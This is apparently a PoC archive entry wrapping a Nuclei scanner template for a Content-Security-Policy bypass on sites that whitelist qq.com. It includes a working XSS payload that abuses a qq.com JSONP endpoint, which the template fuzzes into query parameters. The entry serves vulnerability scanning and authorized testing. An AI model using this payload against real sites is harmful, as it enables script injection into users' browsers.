---
title: 'qq-csp-bypass: Content-Security-Policy Bypass - QQ'
cve: ''
severity: 中危
type: ''
vendor: ''
product: qq
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/qq-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/pb8Cn6wZv-jwgeMv83A6gBqSaqMKPSrtq-cYIOHYe5pLk74SLRgRSnfIJExCjLlCb4STJccIMtlsSSmkOiEX7jguQPJJwvY
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-qq_26650
- https://s4e.io/tools/qq-content-security-policy-bypass-scanner
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://payatu.com/blog/content-security-policy/
- https://github.com/renniepak/CSPBypass
---

# qq-csp-bypass: Content-Security-Policy Bypass - QQ

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pb8Cn6wZv-jwgeMv83A6gBqSaqMKPSrtq-cYIOHYe5pLk74SLRgRSnfIJExCjLlCb4STJccIMtlsSSmkOiEX7jguQPJJwvY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：qq
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: qq-csp-bypass

info:
  name: Content-Security-Policy Bypass - QQ
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,qq,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "qq.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: qq_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://c.y.qq.com/v8/fcg-bin/v8.fcg?&notice=0&format=jsonp&channel=singer&page=list&jsonpCallback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "qq_csp_xss == true"
# digest: 490a00463044022021b279a9bf99a87c06056883ce3fb94b4770ab9fd4debd96c71e0093bd5a290102202f96151e1f884458b5484c95934bc58ef811cc3e35d00c14cb3c4be92a43bd77:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qq-csp-bypass-content-security-policy-bypass-qq.yaml`](../../pocs/2025/2025_qq-csp-bypass-content-security-policy-bypass-qq.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/qq-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-qq_26650
- https://s4e.io/tools/qq-content-security-policy-bypass-scanner
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://payatu.com/blog/content-security-policy/
- https://github.com/renniepak/CSPBypass
